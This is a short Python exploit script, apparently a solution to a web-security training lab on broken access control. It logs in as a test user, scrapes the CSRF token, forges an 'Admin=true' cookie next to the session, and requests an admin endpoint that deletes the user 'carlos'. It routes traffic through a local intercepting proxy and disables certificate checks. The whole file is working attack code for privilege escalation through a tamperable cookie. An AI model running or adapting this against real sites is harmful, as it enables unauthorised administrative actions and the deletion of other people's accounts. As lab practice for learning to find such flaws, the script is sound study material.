import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def get_csrf_token(s,url):
	r=s.get(url+'/my-account',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find('input',{'name':'csrf'})['value']
	return csrf

def access_control(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		res=s.get(url+'/my-account',data=data,verify=False,proxies=proxies)
		session_cookies=res.cookies.get_dict().get('session')
		cookies={'Admin':'true','session':session_cookies}
		response=s.get(url+'/admin/delete?username=carlos',cookies=cookies,verify=False,proxies=proxies)
		if "200"  in str(response.status_code):
			print("[+] Successfully deleted user Carlos")
		else:
			print("[-] Not successful exploit")
	else:
		print("[-] Failed to login")
		sys.exit(-1)
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	access_control(s,url)

